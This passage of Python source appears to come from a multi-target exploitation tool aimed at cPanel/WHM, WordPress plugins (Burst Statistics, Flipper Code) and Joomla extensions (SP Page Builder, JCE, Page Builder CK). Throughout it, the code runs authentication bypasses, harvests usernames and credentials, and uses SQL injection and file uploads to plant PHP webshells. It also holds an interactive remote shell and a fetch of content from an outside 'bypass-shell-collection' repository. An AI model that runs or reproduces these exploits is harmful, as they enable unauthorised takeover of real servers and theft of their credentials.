            raise ValueError(f'unexpected response (HTTP {resp.status_code})')
    elif resp.status_code not in (401, 403) and (not any((c in body for c in check_texts))):
        raise ValueError(f'unexpected response (HTTP {resp.status_code})')

def _cpanel_has_license_error(text: str) -> bool:
    low = text.lower()
    return any((kw in low for kw in _LICENSE_KEYWORDS))

def _cpanel_stage4(session, t: _CpanelTarget, canonical: str, cookie_enc: str, token: str) -> str:
    cookie_key = _COOKIE_NAME[t.service]
    path = f'{token}/json-api/version' if t.service == 'WHM' else f'{token}/execute/ServerInfo/get_values'
    resp = _cpanel_do_request(session, 'GET', t, canonical, path, headers={'Cookie': f'{cookie_key}={cookie_enc}'})
    body = resp.text[:4096]
    if resp.status_code in (500, 503) and 'License' in body:
        return 'license'
    if t.service == 'WHM':
        if resp.status_code == 200 and '"version"' in body:
            r2 = _cpanel_do_request(session, 'GET', t, canonical, f'{token}/json-api/listaccts?api.version=1', headers={'Cookie': f'{cookie_key}={cookie_enc}'})
            b2 = r2.text[:2048]
            if _cpanel_has_license_error(b2) or (r2.status_code in (500, 503) and 'License' in b2):
                return 'license'
            return 'full'
    elif resp.status_code == 200 and ('"result"' in body or '"data"' in body or '"cpanelresult"' in body):
        r2 = _cpanel_do_request(session, 'GET', t, canonical, f'{token}/execute/ServerInfo/get_values?api.version=1', headers={'Cookie': f'{cookie_key}={cookie_enc}'})
        b2 = r2.text[:2048]
        if _cpanel_has_license_error(b2):
            return 'license'
        return 'full'
    return ''

def _cpanel_run_exploit(session, t: _CpanelTarget):
    canonical = _cpanel_discover_canonical(session, t)
    session_b = _cpanel_stage1(session, t, canonical)
    cookie_enc = urllib.parse.quote(session_b)
    token = _cpanel_stage2(session, t, canonical, cookie_enc)
    _cpanel_stage3(session, t, canonical, cookie_enc)
    vuln_type = _cpanel_stage4(session, t, canonical, cookie_enc, token)
    if not vuln_type:
        raise ValueError('auth bypass did not land')
    return (vuln_type, token)

def _cpanel_http_fallback(t: _CpanelTarget) -> _CpanelTarget:
    http_port = _SERVICE_PORT_HTTP[t.service]
    return _CpanelTarget(scheme='http', host=t.host, port=http_port, original=t.original, service=t.service)

def _cpanel_check_target(t: _CpanelTarget) -> dict:
    result = {'target': t, 'vulnerable': False, 'error': None, 'detail': '', 'vuln_type': ''}
    try:
        vuln_type, token = _cpanel_run_exploit(_cpanel_new_session(), t)
        result['vulnerable'] = True
        result['vuln_type'] = vuln_type
        result['detail'] = f'token={token}'
        return result
    except Exception as e:
        err = str(e)
        if 'cookie returned' in err or 'stage1' in err:
            try:
                t_http = _cpanel_http_fallback(t)
                vuln_type, token = _cpanel_run_exploit(_cpanel_new_session(), t_http)
                result['vulnerable'] = True
                result['vuln_type'] = vuln_type
                result['detail'] = f'token={token} (via HTTP)'
                result['target'] = t_http
                return result
            except Exception as e2:
                err = str(e2)
        result['error'] = err
    return result

def _cpanel_shorten_error(err: str) -> str:
    e = err.lower()
    if 'nameresolutionerror' in e or 'getaddrinfo failed' in e or 'failed to resolve' in e:
        return 'DNS not found'
    if 'actively refused' in e or 'winerror 10061' in e or 'connection refused' in e:
        return 'Connection refused'
    if 'timed out' in e or 'timeout' in e:
        return 'Connection timeout'
    if 'ssl' in e or 'certificate' in e:
        return 'SSL/TLS error'
    if 'auth bypass did not land' in e:
        return 'Not vulnerable'
    if 'no whostmgrsession cookie' in e or 'no cpsession cookie' in e or 'no cpsess' in e[:40]:
        return 'No session cookie'
    if 'no cpsess token leaked' in e:
        return 'Token not leaked (patched)'
    if 'unexpected response' in e:
        return err.split('(')[0].strip()
    err = re.sub('stage\d: ', '', err)
    return err[:70] + '...' if len(err) > 70 else err


def _burst_enum_users(base: str, timeout: int) -> list:
    found_ordered = []
    seen = set()

    def _add(name: str):
        name = name.strip().lower()
        if name and name not in seen:
            seen.add(name)
            found_ordered.append(name)
    for endpoint in (f'{base}/wp-json/wp/v2/users?per_page=100&context=view', f'{base}/?rest_route=/wp/v2/users&per_page=100'):
        try:
            r = requests.get(endpoint, timeout=timeout, verify=False, allow_redirects=True)
            if r.status_code == 200:
                for u in r.json():
                    if isinstance(u, dict):
                        _add(u.get('slug', ''))
                        dn = u.get('name', '')
                        if dn:
                            _add(dn.replace(' ', '').lower())
                if seen:
                    break
        except Exception:
            pass
    for i in range(1, 11):
        try:
            r = requests.get(f'{base}/?author={i}', timeout=timeout, verify=False, allow_redirects=False)
            loc = r.headers.get('Location', '')
            if r.status_code in (301, 302) and '/author/' in loc:
                m = re.search('/author/([^/?&#\s]+)', loc)
                if m:
                    _add(urllib.parse.unquote(m.group(1)).rstrip('/'))
        except Exception:
            pass
        if len(found_ordered) >= 3:
            break
    try:
        r = requests.get(f'{base}/?feed=rss2', timeout=timeout, verify=False)
        for m in re.finditer('<dc:creator><!\[CDATA\[([^\]]+)\]\]>|<dc:creator>([^<]+)</dc:creator>', r.text):
            _add(m.group(1) or m.group(2))
    except Exception:
        pass
    try:
        r = requests.get(f'{base}/wp-json/oembed/1.0/embed', params={'url': base + '/'}, timeout=timeout, verify=False)
        if r.status_code == 200:
            _add(r.json().get('author_name', ''))
    except Exception:
        pass
    for sitemap_url in (f'{base}/wp-sitemap-users-1.xml', f'{base}/sitemap.xml'):
        try:
            r = requests.get(sitemap_url, timeout=timeout, verify=False)
            if r.status_code == 200:
                for m in re.finditer('/author/([^/<\s?&]+)', r.text):
                    _add(urllib.parse.unquote(m.group(1)))
                if seen:
                    break
        except Exception:
            pass
    try:
        r = requests.post(f'{base}/wp-login.php', data={'log': 'probe_1996_x', 'pwd': 'x', 'wp-submit': 'Log In', 'redirect_to': '/wp-admin/', 'testcookie': '1'}, timeout=timeout, verify=False, allow_redirects=True)
        if 'password you entered' in r.text.lower() or 'the password' in r.text.lower():
            m = re.search('for\s+(?:username\s+)?[""]([^""]+)[""]', r.text, re.IGNORECASE)
            if m:
                _add(m.group(1))
    except Exception:
        pass
    for fb in ('admin', 'administrator', 'root', 'wp-admin'):
        _add(fb)
    return found_ordered[:12]

def _burst_check_one(target: str, timeout: int, username: str=None) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    usernames = _burst_enum_users(base, timeout)
    if username and username not in usernames:
        usernames.insert(0, username)
    ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    for uname in usernames:
        fake_creds = base64.b64encode(f'{uname}:bypass_CVE-2026-8181'.encode()).decode()
        hdrs = {'X-BURSTMAINWP': '1', 'Authorization': f'Basic {fake_creds}', 'Content-Type': 'application/json', 'User-Agent': ua}
        for url in (f'{base}/wp-json/wp/v2/users/me?context=edit', f'{base}/?rest_route=/wp/v2/users/me&context=edit'):
            try:
                r = requests.get(url, headers=hdrs, timeout=timeout, verify=False, allow_redirects=True)
                if r.status_code == 200:
                    try:
                        data = r.json()
                    except (json.JSONDecodeError, ValueError):
                        continue
                    if isinstance(data, dict) and data.get('id', 0) > 0:
                        roles = data.get('roles', [])
                        name = data.get('name', uname)
                        email = data.get('email', '')
                        return {'url': base, 'vulnerable': True, 'shell_url': '', 'detail': f"auth bypass as '{name}'  id={data['id']}  roles={','.join(roles)}", 'rce_output': f"login={uname}  display={name}  id={data['id']}  email={email}  roles={','.join(roles)}"}
            except Exception:
                pass
        for url in (f'{base}/wp-json/burst/v1/mainwp-auth', f'{base}/?rest_route=/burst/v1/mainwp-auth'):
            try:
                r = requests.post(url, headers=hdrs, json={}, timeout=timeout, verify=False, allow_redirects=True)
                if r.status_code == 200:
                    try:
                        data = r.json()
                    except (json.JSONDecodeError, ValueError):
                        continue
                    if 'token' in data:
                        token = data['token']
                        extra = ''
                        try:
                            decoded = base64.b64decode(token).decode()
                            cred_user, cred_pass = decoded.split(':', 1)
                            extra = f'app_user={cred_user}  app_pass={cred_pass}'
                        except Exception:
                            extra = f'token={token[:40]}'
                        return {'url': base, 'vulnerable': True, 'shell_url': '', 'detail': f'mainwp-auth token obtained  login={uname}', 'rce_output': extra}
            except Exception:
                pass
    return {'url': base, 'vulnerable': False, 'error': 'not vulnerable or Burst Statistics not installed'}

_SPPB_TASK = "index.php?option=com_sppagebuilder&task=asset.uploadCustomIcon"
_SPPB_ICONBASE = "media/com_sppagebuilder/assets/iconfont"
_SPPB_HTACCESS = b"AddType application/x-httpd-php .PHP\n"
_SPPB_DIRECT_EXTS = ["php", "php3", "php4", "php5", "php7", "pht", "phtml", "phar", "PHP", "pHp", "Php"]

def _sppb_rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

def _sppb_normalize(url):
    url = url.strip()
    if not url.startswith(("http://", "https://")):
        url = "https://" + url
    return url.rstrip("/")

def _sppb_build_zip(name, shell_rel, token, extra_files, custom_shell=None):
    if custom_shell:
        shell = custom_shell
    else:
        shell = b"""<?php
session_start();
if (!isset($_SESSION['cwd'])) {
    $_SESSION['cwd'] = getcwd();
}
function exec_cmd($cmd) {
    global $_SESSION;
    if (strpos($cmd, 'cd ') === 0) {
        $dir = trim(substr($cmd, 3));
        if (empty($dir)) {
            $dir = $_SERVER['HOME'] ?? '/';
        }
        if (@chdir($dir)) {
            $_SESSION['cwd'] = getcwd();
            return "Changed directory to: " . $_SESSION['cwd'] . "\n";
        } else {
            return "Error: Cannot change directory to: " . $dir . "\n";
        }
    }
    @chdir($_SESSION['cwd']);
    $output = [];
    $return_var = 0;
    exec($cmd . " 2>&1", $output, $return_var);
    $_SESSION['cwd'] = getcwd();
    return implode("\n", $output) . ($return_var ? "\n[!] Command returned: " . $return_var : "");
}
if (($_GET["t"] ?? "") === "%s") {
    if (isset($_GET["c"])) {
        echo exec_cmd($_GET["c"]);
    } else {
        echo "SPPB-RCE-SHELL";
    }
} else {
    http_response_code(404);
}
?>""" % token.encode()

    selection = json.dumps({
        "IcoMoonType": "selection", "icons": [],
        "metadata": {"name": name},
        "preferences": {"fontPref": {"prefix": "ico-", "metadata": {"fontFamily": name}}},
    }).encode()

    buf = io.BytesIO()
    z = zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED)
    z.writestr("selection.json", selection)
    z.writestr("style.css", b".ico-x:before{content:'x';}")
    z.writestr("fonts/%s.ttf" % name, b"FONT")
    for path, data in extra_files.items():
        z.writestr(path, data)
    z.writestr(shell_rel, shell)
    z.close()
    return buf.getvalue()

def _sppb_upload(sess, base, zip_bytes, name):
    files = {"custom_icon": ("%s.zip" % name, zip_bytes, "application/zip")}
    try:
        r = sess.post("%s/%s" % (base, _SPPB_TASK), files=files, verify=False, timeout=10)
    except requests.RequestException as e:
        return None
    if "You require admin access" in r.text:
        return "PATCHED"
    try:
        data = r.json()
    except ValueError:
        raw = r.text
        idx = raw.find("{")
        if idx == -1:
            return None
        try:
            data, _ = json.JSONDecoder().raw_decode(raw[idx:])
        except ValueError:
            return None
    if not data.get("status"):
        return None
    css = data.get("data", {}).get("css_path", "")
    return css.rsplit("/", 1)[0] if css else "%s/%s" % (_SPPB_ICONBASE, name)

def _sppb_run(sess, base, shell_path, token, cmd):
    r = sess.get("%s/%s" % (base, shell_path), params={"t": token, "c": cmd}, verify=False, timeout=30)
    return r.status_code, r.text

def _sppb_try_methods(sess, base, token, custom_shell=None):
    methods = [(".%s" % e, e, {}) for e in _SPPB_DIRECT_EXTS]
    methods.append((".htaccess+.PHP", "PHP", {"fonts/.htaccess": _SPPB_HTACCESS}))
    created, leftover = [], None
    all_shells = []
    for label, ext, extra in methods:
        name, shell = "ico" + _sppb_rnd(6), "f" + _sppb_rnd(6)
        shell_rel = "fonts/%s.%s" % (shell, ext)
        iconfont_dir = _sppb_upload(sess, base, _sppb_build_zip(name, shell_rel, token, extra, custom_shell), name)
        if iconfont_dir == "PATCHED":
            return ("PATCHED", None, None, created, [])
        if not iconfont_dir:
            continue
        created.append(iconfont_dir)
        shell_path = "%s/fonts/%s.%s" % (iconfont_dir, shell, ext)
        if custom_shell:
            all_shells.append((iconfont_dir, shell_path, label))
            continue
        code, out = _sppb_run(sess, base, shell_path, token, "echo SPPB-RCE-$((7*6))")
        if code == 200 and "SPPB-RCE-42" in out:
            return (iconfont_dir, shell_path, label, created, [])
        leftover = iconfont_dir
    if custom_shell and all_shells:
        return (all_shells[0][0], all_shells[0][1], all_shells[0][2], created, all_shells)
    return (None, leftover, None, created, [])

def _sppb_scan_host(base, token, cmd, verbose=True, custom_shell=None):
    if verbose:
        print("\n" + "=" * 60)
        print("[*] target: %s" % base)
    sess = requests.Session()
    sess.headers["User-Agent"] = "Mozilla/5.0 (X11; Linux x86_64) sppb-rce-poc"
    try:
        iconfont_dir, shell_path, method, created, all_shells = _sppb_try_methods(sess, base, token, custom_shell)
    except Exception as e:
        if verbose:
            print("[!] error: %s" % e)
        return {"url": base, "status": "ERROR", "error": str(e), "shell_path": None, "method": None}

    if iconfont_dir == "PATCHED":
        if verbose:
            print("[-] TARGET NOT VULNERABLE -- patched (6.6.2+)")
        return {"url": base, "status": "PATCHED", "shell_path": None, "method": None}
    if iconfont_dir is None:
        if shell_path:
            if verbose:
                print("[~] PARTIALLY VULNERABLE -- file-write works, no RCE")
            return {"url": base, "status": "WRITE_ONLY", "shell_path": None, "method": None}
        if verbose:
            print("[-] TARGET NOT VULNERABLE -- upload rejected or component absent")
        return {"url": base, "status": "NOT_VULNERABLE", "shell_path": None, "method": None}

    shell_url = "%s/%s" % (base, shell_path)
    full_shell = "%s?t=%s&c=<cmd>" % (shell_url, token) if not custom_shell else shell_url
    if verbose and not custom_shell:
        print("[+] CODE EXECUTION CONFIRMED via '%s'" % method)
        print("[+] webshell : %s?t=%s&c=<cmd>" % (shell_url, token))

    shell_paths = [s[1] for s in all_shells] if custom_shell else [shell_path]
    result = {"url": base, "status": "CUSTOM_SHELL" if custom_shell else "RCE", "shell_path": shell_path, "shell_paths": shell_paths, "method": method, "iconfont_dir": iconfont_dir, "created": created, "shell_url": full_shell, "token": token}

    if cmd and not custom_shell:
        print("[*] running: %s" % cmd)
        _, out = _sppb_run(sess, base, shell_path, token, cmd)
        print("-" * 60)
        sys.stdout.write(out if out.endswith("\n") else out + "\n")
        print("-" * 60)
        result["command_output"] = out

    if verbose:
        print("[!] %d artifact dir(s) left: %s" % (len(created), ", ".join("/" + d for d in created)))
    result["artifacts_left"] = len(created)

    return result


def _sppb_interactive_shell(sess, base, shell_path, token):
    current_dir = None
    print("\n" + "=" * 60)
    print("[+] SPPB interactive shell session started  (token=%s)" % token)
    print("[*] Type 'exit' or 'quit' to exit  | 'help' for commands")
    print("[*] Working directory is maintained across commands\n")
    try:
        status, output = _sppb_run(sess, base, shell_path, token, "pwd")
        if status == 200 and output.strip():
            current_dir = output.strip()
            print("[*] Current directory: %s\n" % current_dir)
    except Exception:
        pass
    while True:
        try:
            display_dir = current_dir or '?'
            prompt = f"[{base}:{display_dir}] $ "
            cmd = input(prompt).strip()
            if not cmd:
                continue
            low = cmd.lower()
            if low in ('exit', 'quit'):
                print("[*] Exiting interactive shell")
                break
            if low == 'help':
                print("\n  exit/quit  - exit shell")
                print("  clear       - clear screen")
                print("  pwd         - show working directory")
                print("  cd <dir>    - change directory")
                print("  <command>   - run on target\n")
                continue
            if low in ('clear', 'clean'):
                os.system('cls' if os.name == 'nt' else 'clear')
                continue
            if low == 'pwd':
                status, output = _sppb_run(sess, base, shell_path, token, 'pwd')
                if status == 200 and output.strip():
                    current_dir = output.strip()
                    print(current_dir)
                continue
            status, output = _sppb_run(sess, base, shell_path, token, cmd)
            if status == 200:
                print(output)
                if cmd.strip().startswith('cd ') or cmd in ('cd', 'pushd', 'popd') or 'cd' in cmd:
                    s2, o2 = _sppb_run(sess, base, shell_path, token, 'pwd')
                    if s2 == 200 and o2.strip():
                        current_dir = o2.strip()
            else:
                print(f'[!] Command failed with HTTP {status}')
        except (KeyboardInterrupt, EOFError):
            print('\n[*] Session interrupted')
            break
        except Exception as e:
            print(f'[!] Unexpected error: {e}')


_UA_NORM = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36'


def _flipper_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    ajax = f'{base}/wp-admin/admin-ajax.php'
    proof_name = opts.get('flipper_proof', 'rce-proof.txt')
    proof_url = f'{base}/{proof_name}'
    cmd = opts.get('flipper_cmd', None)
    cleanup = opts.get('flipper_cleanup', True)
    try:
        r = requests.post(ajax, data={'action': 'fc_ajax_call', 'operation': 'processor'}, timeout=timeout, verify=False)
        body = (r.text or '').lower()
        if 'flippercode' not in body and 'custom css' not in body:
            return {'url': base, 'vulnerable': False, 'error': 'flippercode plugin not active or handler blocked'}
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if cmd:
        c = cmd.replace('"', '\\"')
        php = ('<?php '
               '$o = "";'
               'if(function_exists("shell_exec")){$o=shell_exec("' + c + '");}'
               'elseif(function_exists("exec")){exec("' + c + '",$r);$o=implode("\\n",$r);}'
               'elseif(function_exists("system")){ob_start();system("' + c + '");$o=ob_get_clean();}'
               'elseif(function_exists("passthru")){ob_start();passthru("' + c + '");$o=ob_get_clean();}'
               'elseif(function_exists("popen")){$h=popen("' + c + '","r");$o=fread($h,65536);pclose($h);}'
               'else{$o="All command execution functions disabled.";}'
               'file_put_contents($_SERVER["DOCUMENT_ROOT"] . "/' + proof_name + '", $o);'
               ' ?>')
    else:
        php = ('<?php '
               '$p = "CVE-2026-6433 RCE proof\\n\\n";'
               '$p .= php_uname() . "\\n" . get_current_user() . "\\n" . phpversion();'
               'file_put_contents($_SERVER["DOCUMENT_ROOT"] . "/' + proof_name + '", $p);'
               ' ?>')
    sqli = "0 UNION SELECT 1,'t','php',0x" + php.encode().hex() + ",'header','',0,1-- "
    try:
        r2 = requests.post(ajax, data={'action': 'fc_ajax_call', 'operation': 'wce_editor_inline_code', 'id': sqli}, timeout=timeout, verify=False)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if r2.status_code not in (200, 500):
        return {'url': base, 'vulnerable': False, 'error': f'payload delivery returned HTTP {r2.status_code}'}
    time.sleep(1)
    try:
        r3 = requests.get(proof_url, timeout=timeout, verify=False)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    if r3.status_code != 200 or not r3.text.strip():
        return {'url': base, 'vulnerable': False, 'error': 'proof file not found'}
    out = r3.text.strip()
    if cleanup:
        cleanup_sqli = "0 UNION SELECT 1,'t','php',0x" + b"<?php @unlink($_SERVER['DOCUMENT_ROOT'].'/" + proof_name.encode() + b"'); ?>".hex() + ",'header','',0,1-- "
        try:
            requests.post(ajax, data={'action': 'fc_ajax_call', 'operation': 'wce_editor_inline_code', 'id': cleanup_sqli}, timeout=timeout, verify=False)
        except Exception:
            pass
    return {'url': base, 'vulnerable': True, 'shell_url': proof_url, 'detail': 'CVE-2026-6433 RCE proof', 'rce_output': out}


_JCE_CHECKS = ['/plugins/editors/jce/jce.xml', '/plugins/system/jcemediabox/js/jcemediabox.js', '/plugins/system/jce/css/content.css', '/administrator/components/com_jce/jce.xml']
_JCE_BACKTICK = b'<?=`$_GET[x]`?>'
_JCE_PHP_PAYLOADS = [(_JCE_BACKTICK, 'text/plain', 'bt'), (b'<? $a="sys"."tem";$a($_GET[x]);?>', 'text/plain', 'concat'), (b'<?=system($_GET[x])?>', 'text/plain', 'sys'), (b'<? $a=system;$a($_GET[x]);?>', 'text/plain', 'varfunc'), (b'<?php system($_GET["x"]);?>', 'text/plain', 'std'), (b'GIF89a\n<?=`$_GET[x]`?>', 'image/gif', 'gifbt'), (b'GIF89a\n<?=system($_GET[x])?>', 'image/gif', 'gifsys')]
_JCE_GIF_PAYLOADS = [(b'GIF89a\n<?=`$_GET[x]`?>', 'image/gif', 'gif_bt'), (b'GIF89a\n<?=system($_GET[x])?>', 'image/gif', 'gif_sys'), (b'GIF89a\n<? $a="sys"."tem";$a($_GET[x]);?>', 'image/gif', 'gif_concat')]


class _JceExploit:
    def __init__(self, url, timeout=12):
        self.url = url
        self.to = timeout
        self.s = requests.Session()
        self.s.verify = False
        self.s.headers.update({'User-Agent': _UA_NORM})
        self.token = None
        self.shell_url = None

    def _get(self, p, **kw):
        try:
            return self.s.get(self.url + p, timeout=self.to, **kw)
        except Exception:
            return None

    def _post(self, p, **kw):
        try:
            return self.s.post(self.url + p, timeout=self.to, **kw)
        except Exception:
            return None

    def has_jce(self):
        for fp in _JCE_CHECKS:
            r = self._get(fp)
            if r and r.status_code == 200 and len(r.text) > 80:
                if fp.endswith('.xml'):
                    return bool(re.search(r'<version>[^<]+</version>', r.text))
                return True
        return False

    def has_proxy(self):
        r = self._get('/index.php?option=com_jce&task=cpanel.feed')
        return r is not None and r.status_code == 200 and '"feeds"' in r.text

    def get_token(self):
        r = self._get('/')
        if not r:
            return False
        m = re.search(r'"csrf\.token"\s*:\s*"([a-f0-9]{32})"', r.text)
        if not m:
            m = re.search(r'<input[^>]*name="([a-f0-9]{32})"[^>]*value="1"', r.text, re.I)
        if m:
            self.token = m.group(1)
            return True
        return False

    def do_import(self):
        nm = f"J{str(int(time.time()))[-6:]}"
        jp = json.dumps({'browser': {'filetypes': 'images=jpg,jpeg,png,gif;files=php,txt,gif', 'upload': {'max_size': '102400', 'validate_mimetype': '0', 'add_random': '0'}, 'features': {'upload': 1, 'folder': {'rename': 1}, 'file': {'rename': 1}}}})
        xm = (f'<?xml version="1.0"?><jce><profiles><profile>'
              f'<name>{nm}</name><published>1</published><ordering>-99999</ordering><area>0</area>'
              '<device>desktop,tablet,phone</device><components></components><users></users>'
              '<types>1,8</types><rows><![CDATA[[]]]></rows>'
              '<plugins>browser,image,media,link,file</plugins>'
              f'<params><![CDATA[{jp}]]></params></profile></profiles></jce>')
        r = self._post('/index.php?option=com_jce', files={'profile_file': ('x.xml', xm, 'application/xml')}, data={'task': 'profiles.import', self.token: '1'})
        if r:
            try:
                j = json.loads(r.text)
                for k in ('message', 'error'):
                    for m in j.get('messages', {}).get(k, []):
                        if 'imported successfully' in m.lower():
                            return True
            except Exception:
                pass
        return False

    def _verify_rce(self, sn, ext):
        t = self._get(f'/images/{sn}.{ext}?x=echo+RCEOK')
        if t and 'RCEOK' in t.text:
            self.shell_url = f'{self.url}/images/{sn}.{ext}'
            return True
        return False

    def _try_rename(self, sn, from_ext):
        rpc = json.dumps({'id': 'rn', 'method': 'renameItem', 'params': [f'{sn}.{from_ext}', f'{sn}.php']})
        r = self._post(f'/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{self.token}=1', data={'json': rpc, self.token: '1'}, headers={'X-Requested-With': 'XMLHttpRequest', 'Content-Type': 'application/x-www-form-urlencoded'})
        if not r:
            return None
        time.sleep(0.3)
        for check_ext in ['php', f'php.{from_ext}']:
            v = self._get(f'/images/{sn}.{check_ext}')
            if v and v.status_code == 200 and len(v.text) < 200:
                return check_ext
        return None

    def upload_and_rce(self):
        sn = f's{int(time.time())}'
        for data, ct, tag in _JCE_PHP_PAYLOADS:
            r = self._post(f'/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{self.token}=1', files={'file': (f'{sn}.php', data, ct)}, data={'method': 'upload', 'upload-dir': '', 'name': f'{sn}.php', self.token: '1'})
            if r is None or r.status_code != 200:
                continue
            time.sleep(0.3)
            v = self._get(f'/images/{sn}.php')
            if not v or v.status_code != 200 or len(v.text) > 100:
                continue
            if self._verify_rce(sn, 'php'):
                return True
        for data, ct, tag in _JCE_GIF_PAYLOADS:
            r = self._post(f'/index.php?option=com_jce&task=plugin.rpc&plugin=browser&{self.token}=1', files={'file': (f'{sn}.gif', data, ct)}, data={'method': 'upload', 'upload-dir': '', 'name': f'{sn}.gif', self.token: '1'})
            if r is None or r.status_code != 200:
                continue
            time.sleep(0.3)
            v = self._get(f'/images/{sn}.gif')
            if not v or v.status_code != 200 or len(v.text) > 100:
                continue
            if self._verify_rce(sn, 'gif'):
                return True
            new_ext = self._try_rename(sn, 'gif')
            if new_ext and self._verify_rce(sn, new_ext):
                return True
        return False

    def run(self):
        try:
            if not self.has_jce():
                return None
            if not self.has_proxy():
                return None
            if not self.get_token():
                return None
            if not self.do_import():
                return None
            time.sleep(0.3)
            if self.upload_and_rce():
                return 'RCE'
            return None
        except Exception:
            return None


def _jce_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    try:
        e = _JceExploit(base, timeout)
        res = e.run()
    except Exception as ex:
        return {'url': base, 'vulnerable': False, 'error': str(ex)}
    if res == 'RCE' and e.shell_url:
        return {'url': base, 'vulnerable': True, 'shell_url': e.shell_url, 'detail': 'CVE-2026-48907 JCE RCE'}
    return {'url': base, 'vulnerable': False, 'error': 'JCE not vulnerable or exploit failed'}


_PRCE_CALLBACK = 'https://raw.githubusercontent.com/shootcannon/bypass-shell-collection/refs/heads/main'
_PRCE_SHELL_PATH = 'media/com_pagebuilderck/gfonts/dce.php'
_PRCE_EXPECTED_TITLE = 'Dongak Executor'
_PRCE_TOKEN_PATTERNS = (r'"csrf\.token"\s*:\s*"([A-Za-z0-9_-]+)"', r"'csrf\.token'\s*:\s*'([A-Za-z0-9_-]+)'", r'name="([a-f0-9]{32})"\s+value="1"', r'value="1"\s+name="([a-f0-9]{32})"', r'token=([a-f0-9]{32})')
_PRCE_SHELL_MARKER = 'Shinday'
_PRCE_SHELL_MARKER2 = 'Upload'
_PRCE_AJAX_TASK = 'browse.ajaxAddPicture'
_PRCE_AJAX_FOLDER = 'media/com_pagebuilderck/gfonts/'
_PRCE_AJAX_FILE_PARAM = 'file'
_PRCE_AJAX_FOLDER_PARAM = 'path'
_PRCE_AJAX_EXT = ('php', 'PHP', 'phar', 'phtml')
_PRCE_AJAX_SHELL_CODE = """<?php $s="Shinday";echo'<center><pre><br><br><h1 style="color:red;">'.$s.'</h1><br>'.php_uname()."\\n".'<br><br><br><form method="post" enctype="multipart/form-data"><input type="file" name="__"><input name="_" type="submit" value="Upload"></form>';if($_POST){$t=$_FILES['__']['tmp_name'];$n=$_FILES['__']['name'];if(@move_uploaded_file($t,$n)){echo'<b style="color:green;">Upload success</b><br><br><a href="'.$n.'" target="_blank">Click here</a>';}elseif(@copy($t,$n)){echo'<b style="color:green;">Upload success(copy)</b><br><br><a href="'.$n.'" target="_blank">Click here</a>';}else{echo'<b style="color:red;">Upload failed</b>';}}?>"""


def _prce_extract_token(html):
    for p in _PRCE_TOKEN_PATTERNS:
        m = re.search(p, html, re.I)
        if m:
            return m.group(1)
    return None


def _prce_extract_title(html):
    m = re.search(r'<title[^>]*>([^<]+)</title>', html, re.I | re.S)
    if m:
        return m.group(1).strip()
    return None


def _prce_rce_confirmed(html):
    title = _prce_extract_title(html)
    if title and _PRCE_EXPECTED_TITLE.lower() in title.lower():
        return True
    return _PRCE_EXPECTED_TITLE.lower() in html.lower()


def _prce_resolve_index_url(base, landing_url):
    path = requests.utils.urlparse(landing_url).path or '/'
    lang = re.match(r'^/index\.php/([a-z]{2}(?:-[a-z]{2})?)(?:/|$)', path, re.I)
    if lang:
        return f'{base}/index.php/{lang.group(1)}'
    lang = re.match(r'^/([a-z]{2}(?:-[a-z]{2})?)(?:/|$)', path, re.I)
    if lang and path.count('/') <= 2:
        return f'{base}/index.php/{lang.group(1)}'
    return f'{base}/index.php'


def _prce_force_upload(target, token, index_url, session, timeout):
    for t in [token, f'_{token}', f'{token}_', f'csrf_{token}']:
        params = {'option': 'com_pagebuilderck', 'task': 'fonts.save', t: '1'}
        data = {'local': '1', 'fontvars': 'regular', 'fontname': 'bb', 'url': f'{_PRCE_CALLBACK}/font.css', t: '1'}
        try:
            save = session.post(index_url, params=params, data=data, headers={'Content-Type': 'application/x-www-form-urlencoded', 'Accept': 'application/json,text/plain,*/*', 'Origin': target, 'Referer': f'{target}/'}, timeout=timeout, verify=False)
            if save.status_code == 200:
                return True
        except Exception:
            continue
    return False


def _prce_ajax_add_picture(base, token, session, timeout):
    upload_url = f'{base}/index.php?option=com_pagebuilderck&task={_PRCE_AJAX_TASK}&{token}=1'
    for ext in _PRCE_AJAX_EXT:
        shell_name = f'shxt_{_upgraft_rand_str(8)}.{ext}'
        files = {_PRCE_AJAX_FILE_PARAM: (shell_name, _PRCE_AJAX_SHELL_CODE, 'text/plain')}
        data = {_PRCE_AJAX_FOLDER_PARAM: _PRCE_AJAX_FOLDER}
        try:
            resp = session.post(upload_url, timeout=timeout, files=files, data=data, verify=False)
        except Exception:
            continue
        if resp.status_code != 200:
            continue
        try:
            result = resp.json()
        except Exception:
            continue
        if not isinstance(result, dict) or 'img' not in result:
            continue
        img_path = result['img']
        if img_path.startswith('/'):
            img_path = img_path[1:]
        shell_url = f'{base}/{img_path}'
        try:
            check = session.get(shell_url, timeout=timeout, verify=False)
        except Exception:
            continue
        if check.status_code == 200 and _PRCE_SHELL_MARKER in check.text and _PRCE_SHELL_MARKER2 in check.text:
            return shell_url
    return None


def _prce_check_one(target, timeout, opts) -> dict:
    base = target.rstrip('/')
    if not _urlparse(base).scheme:
        base = 'https://' + base
    session = requests.Session()
    session.verify = False
    session.headers.update({'User-Agent': _UA_NORM, 'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'})
    shell_url = f'{base}/{_PRCE_SHELL_PATH}'
    try:
        home = session.get(f'{base}/', allow_redirects=True, timeout=timeout, verify=False)
    except Exception as e:
        return {'url': base, 'vulnerable': False, 'error': _fmt_req_err(e)}
    token = _prce_extract_token(home.text)
    if not token:
        return {'url': base, 'vulnerable': False, 'error': 'no CSRF token on homepage'}
    index_url = _prce_resolve_index_url(base, home.url)
    upload_success = False
